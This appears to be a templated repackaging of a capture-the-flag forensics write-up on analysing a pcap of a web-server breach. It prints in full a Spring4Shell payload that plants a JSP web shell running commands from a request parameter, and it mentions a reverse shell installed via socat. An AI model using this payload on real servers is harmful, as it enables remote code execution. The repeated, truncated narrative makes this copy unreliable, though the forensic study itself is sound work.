# Wrong Spooky Season

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-977AAF65FC030B44`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBoo/Forensics/Wrong-Spooky-Season/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBoo/Forensics/Wrong-Spooky-Season/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

"I told them it was too soon and in the wrong season to deploy such a website, but they assured me that theming it properly would be enough to stop the ghosts from haunting us. I was wrong." Now there is an internal breach in the Spooky Network and you need to find out what happened. Analyze the the network traffic and find how the scary ghosts got in and what they did. Difficulty: Easy Overall difficulty for me: Very easy

## Concept

"I told them it was too soon and in the wrong season to deploy such a website, but they assured me that theming it properly would be enough to stop the ghosts from haunting us. I was wrong." Now there is an internal breach in the Spooky Network and you need to find out what happened. Analyze the the network traffic and find how the scary ghosts got in and what they did. Difficulty: Easy Overall difficulty for me: Very easy

## Objective

Reproduce the documented solution for Wrong Spooky Season and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Find the flag
- Find the flag (command 2)
- Find the flag (command 3)

## Tools

socat, file, wireshark, cyberchef

## Phases

### flag_recovery: Find the flag

In this challenge, we can download a file! It's a pcap file! Let's open it in WireShark! That's a lot of HTTP packets! Let's filter HTTP all requests! The attacker ({target_ip}) looks like has sent a POST request, which uploaded a JSP reverse shell on the web server! In the second POST request, I see this: Let's URL decode that in CyberChef: After some googling, this is a Spring4Shell payload! In the last HTTP GET request, we can see that the threat actor is installing socat in the victim syst

Documented artifact:
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season]
└─# unzip forensics_wrong_spooky_season.zip 
Archive:  forensics_wrong_spooky_season.zip
  inflating: capture.pcap

┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season]
└─# file capture.pcap     
capture.pcap: pcap capture file, microsecond ts (little-endian) - version 2.4 (Ethernet, capture length 262144)

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season]
└─# wireshark capture.pcap

### flag_recovery: Find the flag (command 2)

In this challenge, we can download a file! It's a pcap file! Let's open it in WireShark! That's a lot of HTTP packets! Let's filter HTTP all requests! The attacker ({target_ip}) looks like has sent a POST request, which uploaded a JSP reverse shell on the web server! In the second POST request, I see this: Let's URL decode that in CyberChef: After some googling, this is a Spring4Shell payload! In the last HTTP GET request, we can see that the threat actor is installing socat in the victim syst

```java
class.module.classLoader.resources.context.parent.pipeline.first.pattern=%{prefix}i java.io.InputStream in = %{c}i.getRuntime().exec(request.getParameter("cmd")).getInputStream(); int a = -1; byte[] b = new byte[2048]; while((a=in.read(b))!=-1){ out.println(new String(b)); } %{suffix}i&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&class.module.classLoader.resources.context.parent.pipeline.first.prefix=e4d1c32a56ca15b3&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season]
└─# wireshark capture.pcap

### flag_recovery: Find the flag (command 3)

In this challenge, we can download a file! It's a pcap file! Let's open it in WireShark! That's a lot of HTTP packets! Let's filter HTTP all requests! The attacker ({target_ip}) looks like has sent a POST request, which uploaded a JSP reverse shell on the web server! In the second POST request, I see this: Let's URL decode that in CyberChef: After some googling, this is a Spring4Shell payload! In the last HTTP GET request, we can see that the threat actor is installing socat in the victim syst

Documented artifact:
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season]
└─# echo "==gC9FSI5tGMwA3cfRjd0o2Xz0GNjNjYfR3c1p2Xn5WMyBXNfRjd0o2eCRFS" | rev
SFRCe2o0djRfNXByMW5nX2p1c3RfYjNjNG0zX2o0djRfc3AwMGt5ISF9Cg==

┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season]
└─# echo "==gC9FSI5tGMwA3cfRjd0o2Xz0GNjNjYfR3c1p2Xn5WMyBXNfRjd0o2eCRFS" | rev | base64 -d
<REDACTED_FLAG>

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season]
└─# wireshark capture.pcap

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBoo/Forensics/Wrong-Spooky-Season/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBoo/Forensics/Wrong-Spooky-Season/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
